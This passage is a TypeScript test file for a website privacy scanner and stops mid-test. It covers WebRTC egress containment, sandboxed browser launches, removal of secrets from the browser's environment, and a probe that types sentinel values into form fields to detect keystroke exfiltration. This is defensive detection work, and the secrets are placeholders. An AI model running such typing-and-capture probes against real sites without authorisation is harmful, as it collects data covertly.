import assert from "node:assert/strict";
import { createHash, generateKeyPairSync, sign } from "node:crypto";
import { promises as dnsPromises } from "node:dns";
import { readFile } from "node:fs/promises";
import path from "node:path";
import { createServer } from "node:http";
import { createSecureServer } from "node:http2";
import { connect, createServer as createNetServer, type Socket } from "node:net";
import { getCACertificates, setDefaultCACertificates } from "node:tls";
import { test } from "node:test";
import { pathToFileURL } from "node:url";
import { chromium, type Frame, type Page, type LaunchOptions } from "playwright";
import { scanSiteV3 } from "./v3/scanner";
import { browserForRendering } from "./local-pdf-browser";
import {
  PAGE_SUBJECT_CAPTURE_LOSS_DETAIL,
  PAGE_SUBJECT_UNVERIFIED_WARNING,
  SUSPECTED_CHALLENGE_OR_SOFT_BLOCK_WARNING
} from "./bot-wall-classifier";
import { RedactionPass, redactScanResultV1, redactScannerWarnings } from "./redact-scan-report-v1";
import { createConsentComparisonReport, createShieldsComparisonReport } from "./compare-reports";
import { legacyComparisonDecision } from "./comparison-decision";
import { comparisonEligibility, runHitKeystrokeProbeRequestsOmitted } from "./comparison-eligibility";
import { consentInteractionWarning, findAndClickConsentControl } from "./consent-interaction";
import { CONSENT_INTERACTION_LEFT_SUBJECT_WARNING } from "./consent-subject-loss-warning";
import { ACTIVE_PROBE_SUBJECT_WARNING } from "./active-probe-subject-warnings";
import { PublicScanError } from "./public-errors";
import { PublicUrlDnsTimeoutError, PublicUrlDnsUnavailableError } from "./url-safety";
import { TCF_API_METHOD } from "./consent-verification";
import { GPC_WORKER_CAPTURE_LOSS_WARNING, gpcWorkerCaptureLossCount } from "./gpc-injection";
import { createSentinel, sentinelEncodings } from "./keystroke-exfiltration";
import { DETECTOR_VERSIONS, MeasurementKernel } from "./measurement-kernel";
import { buildScanConditions, buildScanResult } from "./scan-result-builder";
import {
  MAX_RECORDED_REQUEST_URL_CHARS,
  ScanNetworkRecorder, withScanDeadline } from "./scan-runtime";
import type { FingerprintDetectionSummary, ScanResult } from "./types";
import {
  blockedNavigationMayCarrySentinel,
  boundedPolicyTextFromWire,
  boundedTextWithoutClosedPanelsFromWire,
  browserProcessEnvironment,
  captureProbeRequest,
  classifyNavigationFailure,
  CNAME_MAX_HOPS,
  completedKeystrokeProbeOutcome,
  closeSharedBrowserForTests,
  createContextOptions,
  createProbeRequestCaptureState,
  decideRoutedRequest,
  fingerprintFrameCoverageStatus,
  fingerprintObserverLossRealms,
  fingerprintWorkerRealmLoss,
  incompleteKeystrokeProbeRequestLoss,
  phaseAwareFingerprintEvents,
  freezePassiveShieldsFacts,
  frozenSubjectDocumentStatus,
  MAX_RECORDED_REQUESTS,
  MAX_CAPTURED_BODY_CHARS,
  MAX_POLICY_TEXT_CHARS,
  MAX_PROBE_CAPTURED_REQUESTS,
  MAX_PROBE_FIELD_CANDIDATES,
  MAX_PROBE_FIELDS,
  KEYSTROKE_PROBE_STEP_TIMEOUT_MS,
  isTimeoutError,
  keystrokeProbeScanWarnings,
  NON_HTTP_WARNING_EXAMPLE_LIMIT,
  phaseAwareDetections,
  retainedScanEvidenceDiagnostics,
  SCAN_CHROMIUM_LAUNCH_ARGS,
  ScanRequestBudget,
  scannerEgressLabel,
  scannerEgressRegion,
  scanSite,
  scanSiteWithMeasurement,
  scanTimeout,
  SCAN_SETUP_TIMEOUT_MESSAGE,
  NAVIGATION_WINDOW_CUT_MESSAGE,
  setupScanTimeout,
  navigationTimeoutError,
  navigationGuardRefusal,
  PAGE_IS_DOWNLOAD_MESSAGE,
  PAGE_CRASHED_MESSAGE,
  PAGE_LOAD_FAILED_MESSAGE,
  UNATTRIBUTED_NAVIGATION_FAILURE_MESSAGE,
  ScanWarningCollector,
  probeKeystrokeExfiltration,
  proxyEndpointKey,
  proxyRecordIncomplete,
  resolveCnameChainViaDns,
  sameScanSubjectUrl,
  typeSentinelIntoFields,
  type KeystrokeProbeLifecycle,
  type ScanEvidenceDiagnostics
} from "./scanner";
import {
  consentBannerObserveCalibrationFact,
  createNodeScanMeasurementEnvelope
} from "./node-scan-measurement";
import {
  MAX_RECORDED_PROXY_BLOCKS,
  type BlockedProxyTarget,
  type PublicScanProxyDiagnostics
} from "./public-scan-proxy";
import {
  AUXILIARY_PAGE_REQUESTS_BLOCKED_WARNING,
  CNAME_CANDIDATES_OMITTED_WARNING,
  CNAME_LOOKUP_FAILED_WARNING,
  CONSENT_BANNER_CHECK_INCOMPLETE_WARNING,
  FINGERPRINT_CANVAS_EVIDENCE_BOUNDED_WARNING,
  FINGERPRINT_CANVAS_FONT_EVIDENCE_BOUNDED_WARNING,
  FINGERPRINT_LISTENER_ATTRIBUTION_LOSS_WARNING,
  FINGERPRINT_OBSERVER_CAPTURE_LOSS_WARNING,
  INVALID_UPSTREAM_RESPONSE_WARNING,
  KEYSTROKE_PROBE_INCOMPLETE_WARNING,
  KEYSTROKE_PROBE_NAVIGATION_STOPPED_WARNING,
  KEYSTROKE_PROBE_PAGE_LEFT_WARNING,
  KEYSTROKE_PROBE_REQUEST_UNREAD_WARNING,
  KEYSTROKE_PROBE_TEST_INCOMPLETE_WARNING,
  MAX_CAPTURED_STORAGE_KEY_CHARS,
  PAGE_LEFT_SUBJECT_BEFORE_STATE_WARNING,
  PIXEL_DECODE_CAPTURE_LOSS_WARNING,
  POLICY_LINK_SEARCH_INCOMPLETE_WARNING,
  STORAGE_SNAPSHOT_CAPTURE_LOSS_WARNING
} from "./scan-runtime";
import { resolveScannerEgressLabel, resolveScannerEgressRegion } from "./scanner-egress";
import { buildReportFacts } from "./report-facts";
import { buildRuntimeScanReportV2R2 } from "./scan-report-v2-runtime-builder";
import { toPublicScanReportR2 } from "./scan-report-v2-r2-projection";
import {
  requestEvidenceState,
  runInCorpusDistributionPopulation,
  viewFromV1Report,
  viewFromV2
} from "./scan-report-views";
import { makeScanReportV1 } from "./scan-report-v2-fixtures";

// The compiled tests are CommonJS, whose import() becomes require(); the
// reviewer's CNAME reference is an ES module loaded as one.
const nativeImport = new Function("specifier", "return import(specifier)") as (specifier: string) => Promise<unknown>;

test("scannerEgressLabel canonicalizes unreviewed operator text before r2 collection", () => {
  assert.equal(scannerEgressLabel({}), "this scanner instance");
  assert.equal(
    scannerEgressLabel({ SITE_BEHAVIOR_LAB_SCANNER_EGRESS: " github-actions-ubuntu " }),
    "github-actions-ubuntu"
  );
  assert.equal(scannerEgressLabel({ SITE_BEHAVIOR_LAB_SCANNER_EGRESS: "iad-lab-egress" }), "this scanner instance");
  assert.deepEqual(resolveScannerEgressLabel({ SITE_BEHAVIOR_LAB_SCANNER_EGRESS: "iad-lab-egress" }), {
    status: "canonicalized",
    value: "this scanner instance"
  });
  assert.deepEqual(
    resolveScannerEgressLabel({ SITE_BEHAVIOR_LAB_SCANNER_EGRESS: "controlled-self-hosted" }),
    {
      status: "aliased",
      value: "this scanner instance"
    }
  );
});

test("scannerEgressRegion records only r2-safe explicit regions or complete Cloudflare placement", () => {
  // The r2 comparability gates treat an unrecorded egress region as unknown,
  // and two unknowns never match (RFC 3.2), so a deployment that can name its
  // egress location must record it or every production pair loses its deltas.
  assert.equal(
    scannerEgressRegion({ SITE_BEHAVIOR_LAB_SCANNER_EGRESS_REGION: " us-east " , CLOUDFLARE_REGION: "wnam" }),
    "us-east"
  );
  assert.equal(
    scannerEgressRegion({ CLOUDFLARE_REGION: "wnam", CLOUDFLARE_LOCATION: "Los Angeles", CLOUDFLARE_COUNTRY_A2: "US" }),
    "wnam/Los Angeles/US"
  );
  assert.equal(scannerEgressRegion({ CLOUDFLARE_COUNTRY_A2: "US" }), undefined);
  assert.equal(scannerEgressRegion({ SITE_BEHAVIOR_LAB_SCANNER_EGRESS_REGION: "  " }), undefined);
  assert.equal(scannerEgressRegion({ SITE_BEHAVIOR_LAB_SCANNER_EGRESS_REGION: "unknown" }), undefined);
  assert.equal(scannerEgressRegion({ SITE_BEHAVIOR_LAB_SCANNER_EGRESS_REGION: "x".repeat(65) }), undefined);
  assert.equal(scannerEgressRegion({ SITE_BEHAVIOR_LAB_SCANNER_EGRESS_REGION: "us-west\u0000other" }), undefined);
  assert.equal(scannerEgressRegion({}), undefined);

  assert.deepEqual(resolveScannerEgressRegion({ CLOUDFLARE_COUNTRY_A2: "US" }), { status: "misconfigured" });
  assert.deepEqual(resolveScannerEgressRegion({ SITE_BEHAVIOR_LAB_SCANNER_EGRESS_REGION: "  " }), {
    status: "misconfigured"
  });
  assert.deepEqual(resolveScannerEgressRegion({}), { status: "unrecorded" });
});

test("scan browser launch args contain WebRTC egress containment", () => {
  // ICE/STUN speaks UDP directly to arbitrary hosts, bypassing the HTTP-only
  // scan proxy and its public-address guard; disable_non_proxied_udp is the
  // control that closes that channel (verified at runtime: without it a
  // proxied Chromium still gathers direct-UDP host candidates). Removing this
  // flag reopens direct scanner egress.
  assert.ok(
    SCAN_CHROMIUM_LAUNCH_ARGS.includes("--force-webrtc-ip-handling-policy=disable_non_proxied_udp"),
    "WebRTC containment flag missing from scan launch args"
  );
});

test("v3 and PDF launches request the sandbox and omit application secrets", async t => {
  const secret = "fixture-value-never-passed-to-chromium";
  const previous = {
    SITE_BEHAVIOR_LAB_CHROMIUM_SANDBOX: process.env.SITE_BEHAVIOR_LAB_CHROMIUM_SANDBOX,
    SITE_BEHAVIOR_LAB_SCAN_ACCESS_TOKEN: process.env.SITE_BEHAVIOR_LAB_SCAN_ACCESS_TOKEN
  };
  t.after(() => {
    for (const [key, value] of Object.entries(previous)) {
      if (value === undefined) delete process.env[key];
      else process.env[key] = value;
    }
  });
  process.env.SITE_BEHAVIOR_LAB_CHROMIUM_SANDBOX = "1";
  process.env.SITE_BEHAVIOR_LAB_SCAN_ACCESS_TOKEN = secret;
  const seen: LaunchOptions[] = [];
  t.mock.method(chromium, "launch", async (options: LaunchOptions) => {
    seen.push(options);
    throw new Error("fixture stopped before launch");
  });
  await assert.rejects(scanSiteV3({ url: "http://127.0.0.1/" }, {
    allowLoopbackFixture: true, disableBrowserRetry: true
  }), /fixture stopped before launch/);
  assert.equal(seen.length, 1);
  assert.ok(seen[0].args?.includes("--force-webrtc-ip-handling-policy=disable_non_proxied_udp"));
  await assert.rejects(browserForRendering(), /fixture stopped before launch/);
  assert.equal(seen.length, 2);
  for (const options of seen) {
    assert.equal(options.chromiumSandbox, true);
    assert.ok(options.env, "omitting env inherits the server environment");
    assert.ok(!Object.values(options.env).includes(secret));
  }
});

test("scan browser child environment preserves runtime essentials but strips application secrets", () => {
  const child = browserProcessEnvironment({
    HOME: "/home/pwuser",
    PATH: "/usr/bin:/bin",
    LANG: "en_US.UTF-8",
    XDG_RUNTIME_DIR: "/tmp/runtime",
    SITE_BEHAVIOR_LAB_R2_SECRET_ACCESS_KEY: "r2-secret",
    SITE_BEHAVIOR_LAB_TURNSTILE_SECRET_KEY: "turnstile-secret",
    SITE_BEHAVIOR_LAB_SCAN_ACCESS_TOKEN: "scan-secret",
    AWS_SECRET_ACCESS_KEY: "aws-secret",
    HTTP_PROXY: "http://unexpected-proxy.test"
  });

  assert.deepEqual(child, {
    HOME: "/home/pwuser",
    LANG: "en_US.UTF-8",
    PATH: "/usr/bin:/bin",
    XDG_RUNTIME_DIR: "/tmp/runtime"
  });
  assert.equal(Object.values(child).some((value) => value.includes("secret")), false);
});

test("scan browser contexts block Service Workers on desktop and mobile", () => {
  for (const device of ["desktop", "mobile"] as const) {
    const options = createContextOptions(
      { url: "https://example.com/", device, gpcEnabled: false, consentMode: "observe" },
      "http://127.0.0.1:9000"
    );
    assert.equal(options.serviceWorkers, "block");
  }
});

test("fingerprint frame coverage never treats one readable frame as complete coverage for two attempted frames", () => {
  assert.equal(fingerprintFrameCoverageStatus({ attemptedFrames: 2, readableFrames: 1 }), "partial");
  assert.equal(fingerprintFrameCoverageStatus({ attemptedFrames: 1, readableFrames: 0 }), "failed");
  assert.equal(fingerprintFrameCoverageStatus({ attemptedFrames: 2, readableFrames: 2 }), "complete");
});

test("post-consent subject checks require the exact normalized HTTP(S) origin", () => {
  assert.equal(sameScanSubjectUrl("https://www.example.com/after", "https://www.example.com/before"), true);
  assert.equal(sameScanSubjectUrl("https://account.example.com/after", "https://www.example.com/before"), false);
  assert.equal(sameScanSubjectUrl("http://www.example.com/after", "https://www.example.com/before"), false);
  assert.equal(sameScanSubjectUrl("https://www.example.com:8443/after", "https://www.example.com/before"), false);
  assert.equal(sameScanSubjectUrl("ftp://www.example.com/after", "https://www.example.com/before"), false);
  assert.equal(sameScanSubjectUrl("about:blank", "https://www.example.com/before"), false);
});

test("the subject's HTTP status is the newest delivered document on the frozen subject's origin", () => {
  const served = (url: string, status: number, redirected = false) => ({ url, status, redirected });
  assert.equal(frozenSubjectDocumentStatus([], "https://a.example/", 200), 200);
  assert.equal(frozenSubjectDocumentStatus([], "https://a.example/", null), null);
  assert.equal(
    frozenSubjectDocumentStatus(
      [served("https://a.example/", 200), served("https://a.example/blocked", 403)],
      "https://a.example/blocked",
      200
    ),
    403,
    "the newest document, not the first"
  );
  assert.equal(
    frozenSubjectDocumentStatus(
      [served("https://a.example/deep/route", 404), served("https://a.example/?p=/deep/route", 200)],
      "https://a.example/deep/route",
      404
    ),
    200,
    "matched by origin: the SPA fallback restores the URL that answered 404"
  );
  assert.equal(
    frozenSubjectDocumentStatus(
      [served("https://a.example/", 200), served("https://b.example/", 403)],
      "https://a.example/",
      200
    ),
    200,
    "a newer document on another origin is not the subject's"
  );
  for (const status of [204, 205]) {
    assert.equal(
      frozenSubjectDocumentStatus(
        [served("https://a.example/", 200), served("https://a.example/ping", status)],
        "https://a.example/",
        200
      ),
      200,
      `a ${status} response never commits a document`
    );
  }
  assert.equal(
    frozenSubjectDocumentStatus(
      [served("https://a.example/hop", 302, true), served("https://b.example/", 200)],
      "https://a.example/",
      200
    ),
    200,
    "a redirect hop is never the subject's document"
  );
  assert.equal(
    frozenSubjectDocumentStatus(
      [served("https://a.example/", 200), served("https://a.example/hop", 302, true)],
      "https://a.example/",
      200
    ),
    200,
    "a redirect hop is not newer than the document it left"
  );
  assert.equal(
    frozenSubjectDocumentStatus(
      [served("https://a.example/", 301, true), served("https://a.example/next", 302, true)],
      "https://a.example/",
      418
    ),
    418,
    "with only redirect hops recorded the navigation response stands"
  );
});

test("active input typing stops if focus races an origin change", async () => {
  let currentUrl = "https://www.example.com/form";
  let typed = false;
  const handle = {
    async isVisible() {
      return true;
    },
    async evaluate<Arg>(callback: (element: HTMLElement, arg: Arg) => unknown, arg: Arg) {
      const element = {
        tagName: "INPUT",
        isContentEditable: false,
        getAttribute: () => "text",
        blur: () => true
      } as unknown as HTMLElement;
      Object.defineProperty(globalThis, "test-collector", {
        configurable: true,
        value: {
          fieldType: () => "text",
          focusForProbe: async () => { await handle.focus(); return true; },
          sentinelPresent: () => true,
          blur: () => true
        }
      });
      try {
        return callback(element, arg);
      } finally {
        Reflect.deleteProperty(globalThis, "test-collector");
      }
    },
    async focus() {
      currentUrl = "https://account.example.com/redirected";
    },
    async type() {
      typed = true;
    },
    async dispose() {}
  };
  const page = {
    url: () => currentUrl,
    locator: () => ({
      count: async () => 1,
      nth: () => ({ elementHandle: async () => handle })
    })
  };

  const result = await typeSentinelIntoFields(
    page as unknown as Parameters<typeof typeSentinelIntoFields>[0],
    "synthetic-value",
    "https://www.example.com/form",
    "test-collector",
    Date.now()
  );

  // The one candidate was focused but never typed into, so it yielded no
  // evidence and counts as omitted. omittedCandidateCount now means "candidates
  // this probe did not obtain evidence from", for every reason the loop stops,
  // not just the 64-candidate ceiling.
  assert.deepEqual(result, { count: 0, types: [], subjectLost: true, omittedCandidateCount: 1, preventedFieldCount: 0 });
  assert.equal(typed, false);
});

test("active input typing records a typed field before a failing blur can hide the disclosure", async () => {
  let reportedTypedCount = 0;
  const handle = {
    async isVisible() {
      return true;
    },
    async evaluate<Arg>(callback: (element: HTMLElement, arg: Arg) => unknown, arg: Arg) {
      const element = {
        tagName: "INPUT",
        isContentEditable: false,
        getAttribute: () => "text",
        blur: () => true
      } as unknown as HTMLElement;
      Object.defineProperty(globalThis, "test-collector", {
        configurable: true,
        value: {
          fieldType: () => "text",
          focusForProbe: async () => { await handle.focus(); return true; },
          sentinelPresent: () => true,
          blur: () => {
            throw new Error("execution context disappeared after typing");
          }
        }
      });
      try {
        return callback(element, arg);
      } finally {
        Reflect.deleteProperty(globalThis, "test-collector");
      }
    },
    async focus() {},
    async type() {},
    async dispose() {}
  };
  const page = {
    url: () => "https://www.example.com/form",
    locator: () => ({
      count: async () => 1,
      nth: () => ({ elementHandle: async () => handle })
    })
  };

  const result = await typeSentinelIntoFields(
    page as unknown as Parameters<typeof typeSentinelIntoFields>[0],
    "synthetic-value",
    "https://www.example.com/form",
    "test-collector",
    Date.now(),
    {
      isCancelled: () => false,
      onTypedField: (count) => {
        reportedTypedCount = count;
      }
    }
  );

  assert.equal(reportedTypedCount, 1);
  assert.deepEqual(result, {
    count: 1,
    types: ["text"],
    subjectLost: false,
    omittedCandidateCount: 1,
    preventedFieldCount: 0
  });
});

test("a field that refuses the sentinel is never reported as a typed field", async () => {
  // Playwright's type() resolves against a readonly field, a disabled field,
  // and a field whose keydown handler cancels every event. Counting on that
  // resolution alone published "typed into 1 field" for input the page never
  // accepted, and the keystroke disclosure rests on that count.
  let reportedTypedCount = 0;
  const handle = {
    async isVisible() {
      return true;
    },
    async evaluate<Arg>(callback: (element: HTMLElement, arg: Arg) => unknown, arg: Arg) {
      const element = {
        tagName: "INPUT",
        isContentEditable: false,
        getAttribute: () => "text",
        blur: () => true
      } as unknown as HTMLElement;
      Object.defineProperty(globalThis, "test-collector", {
        configurable: true,
        value: {
          fieldType: () => "text",
          focusForProbe: async () => { await handle.focus(); return true; },
          // The field stayed empty: the page refused the keystrokes.
          sentinelPresent: () => false,
          blur: () => true
        }
      });
      try {
        return callback(element, arg);
      } finally {
        Reflect.deleteProperty(globalThis, "test-collector");
      }
    },
    async focus() {},
    async type() {},
    async dispose() {}
  };
  const page = {
    url: () => "https://www.example.com/form",
    locator: () => ({
      count: async () => 1,
      nth: () => ({ elementHandle: async () => handle })
    })
  };

  const result = await typeSentinelIntoFields(
    page as unknown as Parameters<typeof typeSentinelIntoFields>[0],
    "synthetic-value",
    "https://www.example.com/form",
    "test-collector",
    Date.now(),
    {
      isCancelled: () => false,
      onTypedField: (count) => {
        reportedTypedCount = count;
      }
    }
  );

  assert.equal(reportedTypedCount, 0, "a refused field must not be disclosed as typed");
  assert.deepEqual(result, {
    count: 0,
    types: [],
    subjectLost: false,
    omittedCandidateCount: 0,
    // The probe reached the field and could not exercise it, which is measured
    // coverage lost, not a clean negative.
    preventedFieldCount: 1
  });
});

test("an unresolved keystroke probe censors request evidence at the active-probe phase", () => {
  assert.deepEqual(incompleteKeystrokeProbeRequestLoss(3), {
    family: "requests",
    phaseId: 3,
    kind: "timeout",
    count: 1
  });
});

test("active input typing materializes only the bounded candidate window", async () => {
  let handleReads = 0;
  let disposals = 0;
  const handle = {
    async isVisible() {
      return false;
    },
    async dispose() {
      disposals += 1;
    }
  };
  const page = {
    url: () => "https://www.example.com/form",
    locator: () => ({
      count: async () => 1_000_000,
      nth: () => ({
        elementHandle: async () => {
          handleReads += 1;
          return handle;
        }
      })
    })
  };

  const result = await typeSentinelIntoFields(
    page as unknown as Parameters<typeof typeSentinelIntoFields>[0],
    "synthetic-value",
    "https://www.example.com/form",
    "test-collector",
    Date.now()
  );

  assert.equal(handleReads, MAX_PROBE_FIELD_CANDIDATES);
  assert.equal(disposals, MAX_PROBE_FIELD_CANDIDATES);
  assert.deepEqual(result, {
    count: 0,
    types: [],
    subjectLost: false,
    omittedCandidateCount: 1_000_000 - MAX_PROBE_FIELD_CANDIDATES,
    preventedFieldCount: 0
  });
});

test("the typing loop bounds each candidate lookup itself instead of inheriting Playwright's default", async () => {
  // A page that removes every field on focusin leaves nothing for the next
  // candidate lookup to attach to. Playwright then waits its own default of
  // 30 seconds before throwing, two thirds of the scan budget spent on one
  // await, unless the probe hands it a bound. This fake waits the way
  // Playwright does, for the caller's timeout or the 30 s default, scaled
  // down fifty-fold so the unbounded case fails in tenths of a second rather
  // than stalling the suite.
  const SCALE = 50;
  const PLAYWRIGHT_DEFAULT_TIMEOUT_MS = 30_000;
  const lookupTimeouts: Array<number | undefined> = [];
  let fieldsRemoved = false;
  const handle = {
    async isVisible() {
      return true;
    },
    async evaluate<Arg>(callback: (element: HTMLElement, arg: Arg) => unknown, arg: Arg) {
      const element = {
        tagName: "INPUT",
        isContentEditable: false,
        getAttribute: () => "text",
        blur: () => true
      } as unknown as HTMLElement;
      Object.defineProperty(globalThis, "vanishing-collector", {
        configurable: true,
        value: { fieldType: () => "text",
          focusForProbe: async () => { await handle.focus(); return true; }, sentinelPresent: () => true, blur: () => true }
      });
      try {
        return callback(element, arg);
      } finally {
        Reflect.deleteProperty(globalThis, "vanishing-collector");
      }
    },
    async focus() {
      fieldsRemoved = true;
    },
    async type() {
      throw new Error("Element is not attached to the DOM");
    },
    async dispose() {}
  };
  const page = {
    url: () => "https://www.example.com/form",
    locator: () => ({
      count: async () => 60,
      nth: () => ({
        elementHandle(options?: { timeout?: number }) {
          lookupTimeouts.push(options?.timeout);
          if (!fieldsRemoved) return Promise.resolve(handle);
          const waitMs = options?.timeout ?? PLAYWRIGHT_DEFAULT_TIMEOUT_MS;
          return new Promise<never>((_resolve, reject) => {
            setTimeout(() => reject(new Error(`Timeout ${waitMs}ms exceeded.`)), waitMs / SCALE);
          });
        }
      })
    })
  };
  const typing = (started: number) =>
    typeSentinelIntoFields(
      page as unknown as Parameters<typeof typeSentinelIntoFields>[0],
      "synthetic-value",
      "https://www.example.com/form",
      "vanishing-collector",
      started
    );

  const startedAt = Date.now();
  assert.equal((await typing(startedAt)).omittedCandidateCount, 60);
  const elapsedMs = Date.now() - startedAt;
  assert.ok(
    elapsedMs < PLAYWRIGHT_DEFAULT_TIMEOUT_MS / SCALE,
    `the lookup after the fields vanished took ${elapsedMs}ms at 1/${SCALE} scale, no sooner than Playwright's default`
  );
  // One lookup found the field that then removed the form, the next one waited.
  assert.deepEqual(lookupTimeouts, [KEYSTROKE_PROBE_STEP_TIMEOUT_MS, KEYSTROKE_PROBE_STEP_TIMEOUT_MS]);

  // Near the end of the scan the bound is whatever budget remains, never more.
  lookupTimeouts.length = 0;
  fieldsRemoved = false;
  assert.equal((await typing(Date.now() - 44_500)).omittedCandidateCount, 60);
  assert.equal(lookupTimeouts.length, 2);
  for (const timeout of lookupTimeouts) {
    assert.ok(
      typeof timeout === "number" && timeout > 0 && timeout <= 500,
      `a lookup with 500ms of scan budget left was bounded by ${timeout}ms`
    );
  }

  // With the budget already spent, the probe fails as a scan timeout before
  // asking Playwright for anything.
  lookupTimeouts.length = 0;
  fieldsRemoved = false;
  await assert.rejects(
    typing(Date.now() - 46_000),
    (error: unknown) => error instanceof PublicScanError && error.status === 504
  );
  assert.deepEqual(lookupTimeouts, []);
});

test("active-probe request capture bounds request count, URL length, and body retention", () => {
  const state = createProbeRequestCaptureState();
  let postDataReads = 0;
  for (let index = 0; index < MAX_PROBE_CAPTURED_REQUESTS + 5; index += 1) {
    captureProbeRequest(state, {
      url: () => `https://tracker.example/request-${index}`,
      postData: () => {
        postDataReads += 1;
        return "ok";
      }
    } as never, "example.com");
  }
  assert.equal(state.requests.length, MAX_PROBE_CAPTURED_REQUESTS);
  assert.equal(state.captureLossCount, 5);
  assert.equal(postDataReads, MAX_PROBE_CAPTURED_REQUESTS);

  const oversized = createProbeRequestCaptureState();
  let oversizedPostDataReads = 0;
  captureProbeRequest(oversized, {
    url: () => `https://tracker.example/${"x".repeat(MAX_RECORDED_REQUEST_URL_CHARS)}`,
    postData: () => {
      oversizedPostDataReads += 1;
      return "unused";
    }
  } as never, "example.com");
  assert.equal(oversized.requests.length, 0);
  assert.equal(oversized.captureLossCount, 1);
  assert.equal(oversizedPostDataReads, 0);

  const longBody = createProbeRequestCaptureState();
  captureProbeRequest(longBody, {
    url: () => "https://tracker.example/submit",
    postData: () => "b".repeat(MAX_CAPTURED_BODY_CHARS + 1)
  } as never, "example.com");
  assert.equal(longBody.requests[0].body?.length, MAX_CAPTURED_BODY_CHARS);
  assert.equal(longBody.captureLossCount, 1);

  const unreadableBody = createProbeRequestCaptureState();
  captureProbeRequest(unreadableBody, {
    url: () => "https://tracker.example/submit",
    postData: () => {
      throw new Error("body unavailable");
    }
  } as never, "example.com");
  assert.equal(unreadableBody.requests[0].body, null);
  assert.equal(unreadableBody.captureLossCount, 1);
});

test("fixed keystroke evidence caps emit evidence-cap-reached", () => {
  assert.deepEqual(completedKeystrokeProbeOutcome(null, 4), {
    status: "partial",
    reason: "evidence-cap-reached",
    detection: null,
    captureLossCount: 4
  });
  assert.deepEqual(completedKeystrokeProbeOutcome(null, 0), {
    status: "complete",
    detection: null
  });
  assert.deepEqual(completedKeystrokeProbeOutcome(null, 0, 1), {
    status: "partial",
    reason: "scan-failed",
    detection: null
  });
  assert.deepEqual(completedKeystrokeProbeOutcome(null, 2, 1), {
    status: "partial",
    reason: "scan-failed",
    detection: null,
    captureLossCount: 2
  });
});

test("phase-aware fingerprint detections never assign cumulative evidence to the passive phase", () => {
  const passive: FingerprintDetectionSummary = {
    kind: "canvas-fingerprinting",
    heuristic: "openwpm-canvas-v1",
    count: 1,
    evidence: {
      readApis: ["canvas.toDataURL"],
      maxCanvasWidth: 32,
      maxCanvasHeight: 32,
      maxDistinctTextCharacters: 10,
      maxTextWriteCalls: 1
    }
  };
  const cumulative: FingerprintDetectionSummary = {
    ...passive,
    count: 5,
    evidence: { ...passive.evidence, maxTextWriteCalls: 9 }
  };
  const laterOnly: FingerprintDetectionSummary = {
    kind: "webrtc-fingerprinting",
    heuristic: "webrtc-peerconnection-v1",
    count: 1,
    evidence: {
      constructorCalls: 1,
      createDataChannelCalls: 1,
      createOfferCalls: 0,
      setLocalDescriptionCalls: 0
    }
  };

  const split = phaseAwareDetections([cumulative, laterOnly], [passive], 0, 1);
  assert.equal(split.attributionIncomplete, true);
  assert.deepEqual(split.detections, [
    { ...passive, phaseId: 0 },
    { ...laterOnly, phaseId: 1 }
  ]);
});

test("scanSite rejects a pre-aborted visit before launching browser work", async () => {
  const controller = new AbortController();
  controller.abort();

  await assert.rejects(
    () =>
      scanSite(
        {
          url: "https://example.com/",
          device: "desktop",
          gpcEnabled: true,
          consentMode: "observe"
        },
        { signal: controller.signal }
      ),
    (error) => error instanceof Error && error.name === "AbortError"
  );
});

type TestFrame = {
  parentFrame(): TestFrame | null;
  url(): string;
};

function testFrame(url: string, parent: TestFrame | null = null): TestFrame {
  return {
    parentFrame: () => parent,
    url: () => url
  };
}

const mainFrame = testFrame("https://example.com/");
const routePage = {
  mainFrame: () => mainFrame
};

function routeRequest({
  url,
  method = "GET",
  resourceType = "script",
  navigation = false,
  frame = mainFrame,
  frameThrows = false,
  serviceWorkerUrl = null,
  serviceWorkerUrlThrows = false
}: {
  url: string;
  method?: string;
  resourceType?: string;
  navigation?: boolean;
  frame?: TestFrame;
  frameThrows?: boolean;
  serviceWorkerUrl?: string | null;
  serviceWorkerUrlThrows?: boolean;
}) {
  return {
    frame: () => {
      if (frameThrows) throw new Error("frame unavailable");
      return frame;
    },
    isNavigationRequest: () => navigation,
    method: () => method,
    resourceType: () => resourceType,
    serviceWorker: () =>
      serviceWorkerUrl
        ? {
            url: () => {
              if (serviceWorkerUrlThrows) throw new Error("worker URL unavailable");
              return serviceWorkerUrl;
            }
          }
        : null,
    url: () => url
  };
}


test("scanTimeout returns the smaller of the preferred timeout and remaining scan budget", () => {
  assert.equal(scanTimeout(1_000, 30_000, 2_000), 30_000);
  assert.equal(scanTimeout(1_000, 30_000, 45_000), 1_000);
});

test("scanTimeout throws a public timeout error after the scan budget is exhausted", () => {
  assert.throws(
    () => scanTimeout(1_000, 30_000, 46_000),
    (error) => error instanceof PublicScanError && error.status === 504
  );
});

test("an operation handed to an exhausted deadline is adopted, never abandoned unhandled", async () => {
  // Observed in production at fdcd837: after a site exhausted the scan budget,
  // later withScanDeadline call sites threw from the budget check BEFORE
  // Promise.race could subscribe to the already-created page.evaluate promise.
  // Context teardown then rejected those orphans as process-level
  // unhandledRejection ("Target page, context or browser has been closed"),
  // four times in one featured run. The race itself is safe; the synchronous
  // throw ahead of it was the leak.
  const rejections: unknown[] = [];
  const capture = (reason: unknown) => {
    rejections.push(reason);
  };
  process.on("unhandledRejection", capture);
  try {
    let rejectLater: (reason: Error) => void = () => undefined;
    const straggler = new Promise<never>((_, reject) => {
      rejectLater = reject;
    });
    const exhaustedStart = Date.now() - 10 * 60_000;
    // The default factory throws a plain Error; scanner call sites supply
    // their own PublicScanError factory. The class is not the point here.
    await assert.rejects(() => withScanDeadline(straggler, exhaustedStart, 1_000));
    // The teardown rejection arrives after the deadline error was thrown.
    rejectLater(new Error("page.evaluate: Target page, context or browser has been closed"));
    await new Promise((resolve) => setImmediate(resolve));
    await new Promise((resolve) => setImmediate(resolve));
    assert.deepEqual(rejections, [], "an abandoned operation must be adopted, not left to reject unhandled");
  } finally {
    process.removeListener("unhandledRejection", capture);
  }
});

test("ScanRequestBudget allows exactly the configured request cap and warns once after it", () => {
  const warnings = new ScanWarningCollector();
  const budget = new ScanRequestBudget(warnings, 2);

  assert.equal(budget.allowRoutedHttpRequest(), true);
  assert.equal(budget.allowRoutedHttpRequest(), true);
  assert.equal(budget.allowRoutedHttpRequest(), false);
  assert.equal(budget.allowRoutedHttpRequest(), false);
  assert.deepEqual(warnings.list, ["The scan stopped recording or loading additional requests after 2 requests."]);

  const recordWarnings = new ScanWarningCollector();
  const recordBudget = new ScanRequestBudget(recordWarnings, MAX_RECORDED_REQUESTS);
